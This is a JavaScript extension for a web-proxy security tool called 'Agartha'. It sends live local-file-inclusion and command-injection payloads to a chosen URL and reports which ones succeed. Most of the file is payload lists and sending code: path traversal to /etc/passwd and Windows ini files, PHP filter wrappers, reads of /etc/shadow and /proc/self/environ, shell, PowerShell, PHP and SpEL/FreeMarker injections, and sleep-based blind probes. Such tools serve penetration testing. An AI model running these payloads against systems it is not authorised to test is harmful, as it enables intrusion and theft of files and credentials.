// Agartha — Active LFI/RCE testing with real payloads
// Passive: Identifies parameters that look like file paths or commands.
// Active: Sends LFI and RCE payloads, analyzes responses for indicators of success.

registerExtenderCallbacks({
    extensionName: "Agartha",
    extensionDescription: "Actively tests LFI and RCE vulnerabilities with real payloads including PHP wrappers, command injection, and traversal",
    extensionVersion: "2.0.0",
    extensionAuthor: "Pry"
});

var lfiPayloads = [
    { payload: "../../../../../../etc/passwd", desc: "Unix passwd traversal", indicator: "root:" },
    { payload: "..\\..\\..\\..\\..\\..\\windows\\system.ini", desc: "Windows system.ini", indicator: "[extensions]" },
    { payload: "....//....//....//....//etc/passwd", desc: "Double-slash traversal", indicator: "root:" },
    { payload: "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", desc: "URL-encoded traversal", indicator: "root:" },
    { payload: "..%252f..%252f..%252f..%252fetc/passwd", desc: "Double URL-encoded", indicator: "root:" },
    { payload: "php://filter/convert.base64-encode/resource=/etc/passwd", desc: "PHP base64 filter", indicator: "cm9vd" },
    { payload: "php://filter/convert.base64-encode/resource=index.php", desc: "PHP source disclosure", indicator: "PD9waHA" },
    { payload: "/proc/self/environ", desc: "Proc environ", indicator: "PATH=" },
    { payload: "/proc/self/cmdline", desc: "Proc cmdline", indicator: null },
    { payload: "/etc/hostname", desc: "Hostname file", indicator: null },
    { payload: "....//....//....//....//windows/win.ini", desc: "Win.ini traversal", indicator: "[fonts]" },
    { payload: "/var/log/apache2/access.log", desc: "Apache log", indicator: "GET " },
    { payload: "/var/log/nginx/access.log", desc: "Nginx log", indicator: "GET " }
];

var rcePayloads = [
    { payload: ";id", desc: "Semicolon injection", indicator: "uid=" },
    { payload: "|id", desc: "Pipe injection", indicator: "uid=" },
    { payload: "$(id)", desc: "Command substitution", indicator: "uid=" },
    { payload: "`id`", desc: "Backtick injection", indicator: "uid=" },
    { payload: "||id", desc: "OR injection", indicator: "uid=" },
    { payload: "&&id", desc: "AND injection", indicator: "uid=" },
    { payload: "%0aid", desc: "Newline injection", indicator: "uid=" },
    { payload: ";cat /etc/passwd", desc: "Cat passwd", indicator: "root:" },
    { payload: "|cat /etc/passwd", desc: "Pipe cat passwd", indicator: "root:" },
    { payload: ";whoami", desc: "Whoami", indicator: null },
    { payload: "|whoami", desc: "Pipe whoami", indicator: null },
    { payload: ";dir", desc: "Windows dir", indicator: "<DIR>" },
    { payload: "|type C:\\windows\\system.ini", desc: "Windows type", indicator: "[extensions]" }
];

function extractParams(url, body) {
    var params = [];
    var qIdx = url.indexOf("?");
    if (qIdx !== -1) {
        var queryStr = url.substring(qIdx + 1);
        var hashIdx = queryStr.indexOf("#");
        if (hashIdx !== -1) queryStr = queryStr.substring(0, hashIdx);
        var pairs = queryStr.split("&");
        for (var i = 0; i < pairs.length; i++) {
            var eqIdx = pairs[i].indexOf("=");
            if (eqIdx !== -1) {
                params.push({
                    name: pairs[i].substring(0, eqIdx),
                    value: pairs[i].substring(eqIdx + 1),
                    location: "query"
                });
            }
        }
    }

    if (body) {
        var bodyPairs = body.split("&");
        for (var b = 0; b < bodyPairs.length; b++) {
            var bEqIdx = bodyPairs[b].indexOf("=");
            if (bEqIdx !== -1) {
                params.push({
                    name: bodyPairs[b].substring(0, bEqIdx),
                    value: bodyPairs[b].substring(bEqIdx + 1),
                    location: "body"
                });
            }
        }
    }

    return params;
}

var fileParamNames = [
    "file", "path", "page", "template", "include", "doc", "document",
    "folder", "root", "dir", "load", "read", "content", "resource",
    "view", "module", "name", "lang", "locale", "layout", "theme",
    "skin", "style", "css", "img", "image", "src", "href", "url",
    "filename", "filepath", "download", "source", "location"
];

var cmdParamNames = [
    "cmd", "exec", "command", "run", "process", "ping", "query",
    "search", "jump", "ip", "host", "daemon", "execute", "action",
    "do", "func", "function", "option", "input"
];

function isFileParam(name) {
    var lower = name.toLowerCase();
    for (var i = 0; i < fileParamNames.length; i++) {
        if (lower === fileParamNames[i] || lower.indexOf(fileParamNames[i]) !== -1) {
            return true;
        }
    }
    return false;
}

function isCmdParam(name) {
    var lower = name.toLowerCase();
    for (var i = 0; i < cmdParamNames.length; i++) {
        if (lower === cmdParamNames[i] || lower.indexOf(cmdParamNames[i]) !== -1) {
            return true;
        }
    }
    return false;
}

callbacks.addScannerCheck({
    passiveAuditRequest: function(req, resp) {
        if (!req || !req.url) return [];

        var url = req.url;
        var params = extractParams(url, req.body);
        if (params.length === 0) return [];

        var issues = [];

        for (var i = 0; i < params.length; i++) {
            var param = params[i];

            if (isFileParam(param.name)) {
                issues.push({
                    name: "LFI Candidate: " + param.name,
                    detail: "Parameter '" + param.name + "' in " + param.location + " at " + url +
                        " appears to accept file paths (value: " + param.value + "). Use 'Test LFI Payloads' context action to test.",
                    severity: "info",
                    confidence: "tentative",
                    remediation: "Test with LFI payloads. If vulnerable, implement input validation and use a whitelist.",
                    url: url
                });
            }

            if (isCmdParam(param.name)) {
                issues.push({
                    name: "RCE Candidate: " + param.name,
                    detail: "Parameter '" + param.name + "' in " + param.location + " at " + url +
                        " appears to accept commands (value: " + param.value + "). Use 'Test RCE Payloads' context action to test.",
                    severity: "info",
                    confidence: "tentative",
                    remediation: "Test with RCE payloads. If vulnerable, avoid passing user input to system commands.",
                    url: url
                });
            }
        }

        if (issues.length > 0) {
            callbacks.printOutput("[Agartha] Found " + issues.length + " candidate parameter(s) at " + url);
        }
        return issues;
    }
});

// ========== ACTIVE CONTEXT MENU HANDLERS ==========

// Helper to replace a parameter value in the URL or body
function replaceParam(url, body, paramName, newValue, location) {
    if (location === "query") {
        // Replace in URL query string
        var regex = new RegExp("([?&])" + paramName.replace(/[.*+?^${}()|[\]\\]/g, '\\$&') + "=[^&]*");
        var newUrl = url.replace(regex, "$1" + paramName + "=" + helpers.urlEncode(newValue));
        return { url: newUrl, body: body };
    } else {
        // Replace in body
        var bodyRegex = new RegExp("(^|&)" + paramName.replace(/[.*+?^${}()|[\]\\]/g, '\\$&') + "=[^&]*");
        var newBody = body.replace(bodyRegex, "$1" + paramName + "=" + helpers.urlEncode(newValue));
        return { url: url, body: newBody };
    }
}

callbacks.addContextMenuItem("Test LFI Payloads", "scan");
callbacks.registerContextMenuHandler("scan", function(targetURL, requestData) {
    callbacks.printOutput("\n[Agartha] === Testing LFI Payloads on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "GET";
    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    var params = extractParams(targetURL, body);
    var fileParams = [];
    for (var i = 0; i < params.length; i++) {
        if (isFileParam(params[i].name)) {
            fileParams.push(params[i]);
        }
    }

    if (fileParams.length === 0) {
        // If no file-like params, test all params
        callbacks.printOutput("[Agartha] No file-like parameter names found. Testing all parameters...");
        fileParams = params;
    }

    if (fileParams.length === 0) {
        callbacks.printOutput("[Agartha] Result: No parameters to test.");
        return null;
    }

    // Get baseline
    callbacks.printOutput("[Agartha] Sending baseline request...");
    var baseline = helpers.makeHttpRequest(method, targetURL, headers, body);
    var baselineLen = (baseline && baseline.body) ? baseline.body.length : 0;
    var baselineStatus = baseline ? baseline.status : 0;
    callbacks.printOutput("[Agartha] Baseline: HTTP " + baselineStatus + " (" + baselineLen + " bytes)");

    var findings = 0;

    for (var fp = 0; fp < fileParams.length; fp++) {
        var param = fileParams[fp];
        callbacks.printOutput("\n[Agartha] Testing parameter: " + param.name + " (" + param.location + ")");

        for (var lp = 0; lp < lfiPayloads.length; lp++) {
            var payload = lfiPayloads[lp];
            var replaced = replaceParam(targetURL, body, param.name, payload.payload, param.location);

            var resp = helpers.makeHttpRequest(method, replaced.url, headers, replaced.body);
            if (!resp || !resp.status) continue;

            var respLen = resp.body ? resp.body.length : 0;
            var hasIndicator = payload.indicator && resp.body && resp.body.indexOf(payload.indicator) !== -1;
            var sizeDiff = Math.abs(respLen - baselineLen) > 100;

            if (hasIndicator) {
                callbacks.printOutput("[Agartha] FINDING: " + payload.desc + " -> indicator '" + payload.indicator + "' found! HTTP " + resp.status);
                helpers.reportFinding(
                    "LFI Confirmed: " + param.name + " (" + payload.desc + ")",
                    "high",
                    "The parameter '" + param.name + "' at " + targetURL + " is vulnerable to Local File Inclusion. " +
                    "Payload: " + payload.payload + " (" + payload.desc + "). " +
                    "Response contained indicator: '" + payload.indicator + "' (HTTP " + resp.status + ", " + respLen + " bytes).",
                    targetURL
                );
                findings++;
            } else if (resp.status === 200 && sizeDiff && respLen > baselineLen) {
                callbacks.printOutput("[Agartha] INTERESTING: " + payload.desc + " -> different response size (" + respLen + " vs " + baselineLen + " bytes)");
            } else {
                callbacks.printOutput("[Agartha]   " + payload.desc + ": HTTP " + resp.status + " (" + respLen + " bytes)");
            }
        }
    }

    if (findings === 0) {
        callbacks.printOutput("\n[Agartha] Result: No LFI vulnerabilities confirmed.");
    } else {
        callbacks.printOutput("\n[Agartha] Result: " + findings + " LFI vulnerability(s) confirmed!");
    }
    callbacks.printOutput("[Agartha] === LFI test complete ===\n");
    return null;
});

callbacks.addContextMenuItem("Test RCE Payloads", "test-rce");
callbacks.registerContextMenuHandler("test-rce", function(targetURL, requestData) {
    callbacks.printOutput("\n[Agartha] === Testing RCE Payloads on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "GET";
    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    var params = extractParams(targetURL, body);
    var cmdParams = [];
    for (var i = 0; i < params.length; i++) {
        if (isCmdParam(params[i].name)) {
            cmdParams.push(params[i]);
        }
    }

    if (cmdParams.length === 0) {
        callbacks.printOutput("[Agartha] No command-like parameter names found. Testing all parameters...");
        cmdParams = params;
    }

    if (cmdParams.length === 0) {
        callbacks.printOutput("[Agartha] Result: No parameters to test.");
        return null;
    }

    // Get baseline
    callbacks.printOutput("[Agartha] Sending baseline request...");
    var baseline = helpers.makeHttpRequest(method, targetURL, headers, body);
    var baselineLen = (baseline && baseline.body) ? baseline.body.length : 0;
    var baselineStatus = baseline ? baseline.status : 0;
    callbacks.printOutput("[Agartha] Baseline: HTTP " + baselineStatus + " (" + baselineLen + " bytes)");

    var findings = 0;

    for (var cp = 0; cp < cmdParams.length; cp++) {
        var param = cmdParams[cp];
        callbacks.printOutput("\n[Agartha] Testing parameter: " + param.name + " (" + param.location + ")");

        for (var rp = 0; rp < rcePayloads.length; rp++) {
            var payload = rcePayloads[rp];
            // Append payload to existing value
            var testValue = param.value + payload.payload;
            var replaced = replaceParam(targetURL, body, param.name, testValue, param.location);

            var resp = helpers.makeHttpRequest(method, replaced.url, headers, replaced.body);
            if (!resp || !resp.status) continue;

            var respLen = resp.body ? resp.body.length : 0;
            var hasIndicator = payload.indicator && resp.body && resp.body.indexOf(payload.indicator) !== -1;

            // Also check baseline body didnt already contain the indicator
            var baselineHadIndicator = payload.indicator && baseline && baseline.body && baseline.body.indexOf(payload.indicator) !== -1;

            if (hasIndicator && !baselineHadIndicator) {
                callbacks.printOutput("[Agartha] FINDING: " + payload.desc + " -> indicator '" + payload.indicator + "' found! HTTP " + resp.status);
                helpers.reportFinding(
                    "RCE Confirmed: " + param.name + " (" + payload.desc + ")",
                    "critical",
                    "The parameter '" + param.name + "' at " + targetURL + " is vulnerable to Remote Code Execution. " +
                    "Payload: " + testValue + " (" + payload.desc + "). " +
                    "Response contained indicator: '" + payload.indicator + "' (HTTP " + resp.status + ", " + respLen + " bytes).",
                    targetURL
                );
                findings++;
            } else {
                callbacks.printOutput("[Agartha]   " + payload.desc + ": HTTP " + resp.status + " (" + respLen + " bytes)");
            }
        }
    }

    if (findings === 0) {
        callbacks.printOutput("\n[Agartha] Result: No RCE vulnerabilities confirmed.");
    } else {
        callbacks.printOutput("\n[Agartha] Result: " + findings + " RCE vulnerability(s) confirmed!");
    }
    callbacks.printOutput("[Agartha] === RCE test complete ===\n");
    return null;
});

// ========== OS-SPECIFIC RCE PAYLOAD SETS ==========

var osPayloadSets = {
    "Windows CMD": [
        { payload: "& dir C:\\", indicator: "<DIR>", desc: "dir (Windows directory listing)" },
        { payload: "& type C:\\windows\\system.ini", indicator: "[extensions]", desc: "type system.ini" },
        { payload: "& whoami", indicator: null, desc: "whoami (Windows user)" },
        { payload: "& net user", indicator: null, desc: "net user (list users)" },
        { payload: "& ipconfig", indicator: null, desc: "ipconfig (network config)" },
        { payload: "| type C:\\windows\\win.ini", indicator: "[fonts]", desc: "type win.ini" }
    ],
    "PowerShell": [
        { payload: "| powershell -c Get-Content C:\\windows\\system.ini", indicator: "[extensions]", desc: "Get-Content system.ini" },
        { payload: "| powershell -c Invoke-Expression('whoami')", indicator: null, desc: "Invoke-Expression whoami" },
        { payload: "| powershell -c [System.Environment]::OSVersion", indicator: null, desc: "OS version via .NET" },
        { payload: "| powershell -c Get-Process", indicator: null, desc: "Get-Process (list processes)" },
        { payload: "| powershell -c $env:USERNAME", indicator: null, desc: "Current username" },
        { payload: "| powershell -enc dwBoAG8AYQBtAGkA", indicator: null, desc: "Encoded whoami (base64)" }
    ],
    "Linux": [
        { payload: "; cat /etc/passwd", indicator: "root:", desc: "cat /etc/passwd" },
        { payload: "; id", indicator: "uid=", desc: "id (user identity)" },
        { payload: "; uname -a", indicator: "Linux", desc: "uname -a (kernel info)" },
        { payload: "; ls -la /", indicator: "total", desc: "ls -la / (root listing)" },
        { payload: "| cat /etc/shadow", indicator: "root:", desc: "cat /etc/shadow" },
        { payload: "; ifconfig", indicator: null, desc: "ifconfig (network)" },
        { payload: "$(cat /etc/hostname)", indicator: null, desc: "cat hostname (substitution)" },
        { payload: "`cat /etc/os-release`", indicator: null, desc: "cat os-release (backtick)" }
    ],
    "PHP": [
        { payload: "; system('id')", indicator: "uid=", desc: "PHP system()" },
        { payload: "; exec('id')", indicator: "uid=", desc: "PHP exec()" },
        { payload: "; passthru('id')", indicator: "uid=", desc: "PHP passthru()" },
        { payload: "; shell_exec('id')", indicator: "uid=", desc: "PHP shell_exec()" },
        { payload: "; popen('id','r')", indicator: "uid=", desc: "PHP popen()" },
        { payload: "; proc_open('id')", indicator: null, desc: "PHP proc_open()" },
        { payload: "${system('id')}", indicator: "uid=", desc: "PHP variable function" },
        { payload: "<?php system('id'); ?>", indicator: "uid=", desc: "PHP inline code" }
    ],
    "Java": [
        { payload: "| java.lang.Runtime.getRuntime().exec('id')", indicator: null, desc: "Runtime.exec() via expression" },
        { payload: "${T(java.lang.Runtime).getRuntime().exec('id')}", indicator: null, desc: "Spring SpEL Runtime.exec()" },
        { payload: "${Runtime.getRuntime().exec('cat /etc/passwd')}", indicator: "root:", desc: "SpEL cat passwd" },
        { payload: "#{T(java.lang.Runtime).getRuntime().exec('whoami')}", indicator: null, desc: "SpEL alternate syntax" },
        { payload: "${\"freemarker.template.utility.Execute\"?new()(\"id\")}", indicator: "uid=", desc: "FreeMarker SSTI" },
        { payload: "{{T(java.lang.System).getenv()}}", indicator: null, desc: "SpEL env vars" }
    ]
};

callbacks.addContextMenuItem("Test OS-Specific RCE Payloads", "test-os-rce");
callbacks.registerContextMenuHandler("test-os-rce", function(targetURL, requestData) {
    callbacks.printOutput("\n[Agartha] === Testing OS-Specific RCE Payloads on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "GET";
    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    var params = extractParams(targetURL, body);
    var cmdParams = [];
    for (var i = 0; i < params.length; i++) {
        if (isCmdParam(params[i].name)) {
            cmdParams.push(params[i]);
        }
    }

    if (cmdParams.length === 0) {
        callbacks.printOutput("[Agartha] No command-like parameters found. Testing all parameters...");
        cmdParams = params;
    }

    if (cmdParams.length === 0) {
        callbacks.printOutput("[Agartha] Result: No parameters to test.");
        return null;
    }

    // Get baseline
    callbacks.printOutput("[Agartha] Sending baseline request...");
    var baseline = helpers.makeHttpRequest(method, targetURL, headers, body);
    var baselineLen = (baseline && baseline.body) ? baseline.body.length : 0;
    callbacks.printOutput("[Agartha] Baseline: HTTP " + (baseline ? baseline.status : "err") + " (" + baselineLen + " bytes)");

    var findings = 0;
    var osSetNames = Object.keys(osPayloadSets);

    for (var cp = 0; cp < cmdParams.length; cp++) {
        var param = cmdParams[cp];

        for (var osIdx = 0; osIdx < osSetNames.length; osIdx++) {
            var osName = osSetNames[osIdx];
            var payloads = osPayloadSets[osName];

            callbacks.printOutput("\n[Agartha] Testing " + osName + " payloads on parameter: " + param.name);

            for (var pp = 0; pp < payloads.length; pp++) {
                var payload = payloads[pp];
                var testValue = param.value + payload.payload;
                var replaced = replaceParam(targetURL, body, param.name, testValue, param.location);

                var resp = helpers.makeHttpRequest(method, replaced.url, headers, replaced.body);
                if (!resp || !resp.status) continue;

                var respLen = resp.body ? resp.body.length : 0;
                var hasIndicator = payload.indicator && resp.body && resp.body.indexOf(payload.indicator) !== -1;
                var baselineHadIndicator = payload.indicator && baseline && baseline.body && baseline.body.indexOf(payload.indicator) !== -1;

                if (hasIndicator && !baselineHadIndicator) {
                    callbacks.printOutput("[Agartha] FINDING: " + osName + " " + payload.desc + " -> indicator '" + payload.indicator + "' found!");
                    helpers.reportFinding(
                        "RCE Confirmed (" + osName + "): " + param.name + " (" + payload.desc + ")",
                        "critical",
                        "The parameter '" + param.name + "' at " + targetURL + " is vulnerable to Remote Code Execution via " + osName + ". " +
                        "Payload: " + testValue + " (" + payload.desc + "). " +
                        "Response contained indicator: '" + payload.indicator + "' (HTTP " + resp.status + ", " + respLen + " bytes).",
                        targetURL
                    );
                    findings++;
                } else {
                    callbacks.printOutput("[Agartha]   " + payload.desc + ": HTTP " + resp.status + " (" + respLen + " bytes)");
                }
            }
        }
    }

    if (findings === 0) {
        callbacks.printOutput("\n[Agartha] Result: No OS-specific RCE vulnerabilities confirmed.");
    } else {
        callbacks.printOutput("\n[Agartha] Result: " + findings + " OS-specific RCE vulnerability(s) confirmed!");
    }
    callbacks.printOutput("[Agartha] === OS-specific RCE test complete ===\n");
    return null;
});

// ========== BLIND RCE VIA SLEEP TIMING ==========

callbacks.addContextMenuItem("Test Blind RCE (Sleep Timing)", "test-blind-rce");
callbacks.registerContextMenuHandler("test-blind-rce", function(targetURL, requestData) {
    callbacks.printOutput("\n[Agartha] === Testing Blind RCE via Sleep Timing on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "GET";
    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    var params = extractParams(targetURL, body);
    if (params.length === 0) {
        callbacks.printOutput("[Agartha] Result: No parameters to test.");
        return null;
    }

    // Measure baseline response time
    callbacks.printOutput("[Agartha] Measuring baseline response time...");
    var baseStart = Date.now();
    var baseline = helpers.makeHttpRequest(method, targetURL, headers, body);
    var baseTime = Date.now() - baseStart;
    callbacks.printOutput("[Agartha] Baseline response time: " + baseTime + "ms");

    var sleepPayloads = [
        { payload: "; sleep 5", desc: "Linux sleep 5", os: "Linux" },
        { payload: "| sleep 5", desc: "Linux pipe sleep 5", os: "Linux" },
        { payload: "$(sleep 5)", desc: "Linux substitution sleep 5", os: "Linux" },
        { payload: "`sleep 5`", desc: "Linux backtick sleep 5", os: "Linux" },
        { payload: "%0asleep 5", desc: "Linux newline sleep 5", os: "Linux" },
        { payload: "& ping -n 6 127.0.0.1 &", desc: "Windows ping delay (~5s)", os: "Windows" },
        { payload: "| timeout /T 5 /NOBREAK", desc: "Windows timeout 5s", os: "Windows" },
        { payload: "| powershell -c Start-Sleep -s 5", desc: "PowerShell Start-Sleep 5s", os: "PowerShell" },
        { payload: "; php -r 'sleep(5);'", desc: "PHP sleep 5", os: "PHP" },
        { payload: "${T(java.lang.Thread).sleep(5000)}", desc: "Java Thread.sleep 5s", os: "Java SpEL" }
    ];

    var findings = 0;
    var sleepThreshold = 4000; // If response takes 4+ seconds more than baseline, sleep likely worked

    for (var pi = 0; pi < params.length; pi++) {
        var param = params[pi];
        callbacks.printOutput("\n[Agartha] Testing parameter: " + param.name + " (" + param.location + ")");

        for (var sp = 0; sp < sleepPayloads.length; sp++) {
            var sleepPL = sleepPayloads[sp];
            var testValue = param.value + sleepPL.payload;
            var replaced = replaceParam(targetURL, body, param.name, testValue, param.location);

            var startTime = Date.now();
            var resp = helpers.makeHttpRequest(method, replaced.url, headers, replaced.body);
            var elapsed = Date.now() - startTime;

            if (!resp) {
                callbacks.printOutput("[Agartha]   " + sleepPL.desc + ": no response (" + elapsed + "ms)");
                continue;
            }

            var timeDiff = elapsed - baseTime;
            if (timeDiff >= sleepThreshold) {
                callbacks.printOutput("[Agartha] FINDING: " + sleepPL.desc + " -> " + elapsed + "ms (baseline " + baseTime + "ms, delta " + timeDiff + "ms)");
                helpers.reportFinding(
                    "Blind RCE Confirmed (" + sleepPL.os + "): " + param.name + " via sleep timing",
                    "critical",
                    "The parameter '" + param.name + "' at " + targetURL + " appears vulnerable to blind Remote Code Execution. " +
                    "Payload: " + sleepPL.desc + " caused a " + timeDiff + "ms delay (baseline: " + baseTime + "ms, test: " + elapsed + "ms). " +
                    "This strongly indicates server-side command execution.",
                    targetURL
                );
                findings++;
            } else {
                callbacks.printOutput("[Agartha]   " + sleepPL.desc + ": " + elapsed + "ms (delta " + timeDiff + "ms)");
            }
        }
    }

    if (findings === 0) {
        callbacks.printOutput("\n[Agartha] Result: No blind RCE detected via sleep timing.");
    } else {
        callbacks.printOutput("\n[Agartha] Result: " + findings + " blind RCE finding(s) via sleep timing!");
    }
    callbacks.printOutput("[Agartha] === Blind RCE test complete ===\n");
    return null;
});

// ========== OUTPUT ENCODING DETECTION ==========

callbacks.addContextMenuItem("Detect Output Encoding in Response", "detect-encoding");
callbacks.registerContextMenuHandler("detect-encoding", function(targetURL, requestData) {
    callbacks.printOutput("\n[Agartha] === Detecting Output Encoding in Response from " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "GET";
    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";

    var resp = helpers.makeHttpRequest(method, targetURL, headers, body);
    if (!resp || !resp.body) {
        callbacks.printOutput("[Agartha] Result: No response body.");
        return null;
    }

    var respBody = resp.body;
    callbacks.printOutput("[Agartha] Response: HTTP " + resp.status + " (" + respBody.length + " bytes)");

    var encodingsFound = [];

    // Detect base64-encoded content in response
    var base64Pattern = /[A-Za-z0-9+\/]{20,}={0,2}/g;
    var b64Match;
    var b64Count = 0;
    while ((b64Match = base64Pattern.exec(respBody)) !== null && b64Count < 10) {
        var candidate = b64Match[0];
        if (candidate.length % 4 <= 1) {
            try {
                var decoded = helpers.base64Decode(candidate);
                // Check if decoded content looks like readable text
                var printableCount = 0;
                for (var dc = 0; dc < decoded.length && dc < 100; dc++) {
                    var charCode = decoded.charCodeAt(dc);
                    if (charCode >= 32 && charCode <= 126) printableCount++;
                }
                if (decoded.length > 0 && printableCount / Math.min(decoded.length, 100) > 0.7) {
                    callbacks.printOutput("[Agartha] Base64 detected: " + candidate.substring(0, 60) + "...");
                    callbacks.printOutput("[Agartha]   Decoded: " + decoded.substring(0, 100));
                    encodingsFound.push("base64");
                    b64Count++;
                }
            } catch (e) {
                // Not valid base64
            }
        }
    }

    // Detect hex-encoded content
    var hexPattern = /(?:0x)?([0-9a-fA-F]{20,})/g;
    var hexMatch;
    var hexCount = 0;
    while ((hexMatch = hexPattern.exec(respBody)) !== null && hexCount < 10) {
        var hexStr = hexMatch[1];
        if (hexStr.length % 2 === 0) {
            var hexDecoded = "";
            var isValid = true;
            for (var hi = 0; hi < hexStr.length && hi < 200; hi += 2) {
                var hexByte = parseInt(hexStr.substring(hi, hi + 2), 16);
                if (hexByte >= 32 && hexByte <= 126) {
                    hexDecoded = hexDecoded + String.fromCharCode(hexByte);
                } else if (hexByte === 10 || hexByte === 13) {
                    hexDecoded = hexDecoded + " ";
                } else {
                    isValid = false;
                    break;
                }
            }
            if (isValid && hexDecoded.length > 8) {
                callbacks.printOutput("[Agartha] Hex-encoded detected: " + hexStr.substring(0, 60) + "...");
                callbacks.printOutput("[Agartha]   Decoded: " + hexDecoded.substring(0, 100));
                encodingsFound.push("hex");
                hexCount++;
            }
        }
    }

    // Detect URL-encoded content beyond normal params
    var urlEncPattern = /(%[0-9a-fA-F]{2}){5,}/g;
    var urlEncMatch;
    while ((urlEncMatch = urlEncPattern.exec(respBody)) !== null) {
        var urlEncStr = urlEncMatch[0];
        var urlDecoded = helpers.urlDecode(urlEncStr);
        if (urlDecoded !== urlEncStr && urlDecoded.length > 4) {
            callbacks.printOutput("[Agartha] URL-encoded content: " + urlEncStr.substring(0, 60) + "...");
            callbacks.printOutput("[Agartha]   Decoded: " + urlDecoded.substring(0, 100));
            encodingsFound.push("url-encoding");
            break;
        }
    }

    // Detect HTML entity encoding
    var entityPattern = /(?:&#\d{2,4};){3,}/g;
    var entityMatch;
    if ((entityMatch = entityPattern.exec(respBody)) !== null) {
        callbacks.printOutput("[Agartha] HTML entity encoding detected: " + entityMatch[0].substring(0, 80));
        encodingsFound.push("html-entities");
    }

    // Detect Unicode escape sequences
    var unicodePattern = /(?:\\u[0-9a-fA-F]{4}){3,}/g;
    var unicodeMatch;
    if ((unicodeMatch = unicodePattern.exec(respBody)) !== null) {
        callbacks.printOutput("[Agartha] Unicode escape sequences detected: " + unicodeMatch[0].substring(0, 80));
        encodingsFound.push("unicode-escapes");
    }

    // Summary
    if (encodingsFound.length > 0) {
        var uniqueEncodings = [];
        var seen = {};
        for (var ue = 0; ue < encodingsFound.length; ue++) {
            if (!seen[encodingsFound[ue]]) {
                seen[encodingsFound[ue]] = true;
                uniqueEncodings.push(encodingsFound[ue]);
            }
        }
        callbacks.printOutput("\n[Agartha] Encodings detected: " + uniqueEncodings.join(", "));
        callbacks.printOutput("[Agartha] Tip: If command output is encoded in the response, use matching encoding for exfiltration payloads.");

        helpers.reportFinding(
            "Output Encoding Detected in Response",
            "info",
            "The response from " + targetURL + " contains data in the following encodings: " +
            uniqueEncodings.join(", ") + ". " +
            "If exploiting RCE/LFI, command output may appear in these encoded formats. " +
            "Use corresponding decoding to extract exfiltrated data.",
            targetURL
        );
    } else {
        callbacks.printOutput("[Agartha] No significant encoding patterns detected in response body.");
    }

    callbacks.printOutput("[Agartha] === Output encoding detection complete ===\n");
    return null;
});

callbacks.printOutput("[Agartha] Extension loaded — " + lfiPayloads.length + " LFI, " + rcePayloads.length + " RCE, 5 OS-specific payload sets, blind timing, and encoding detection");
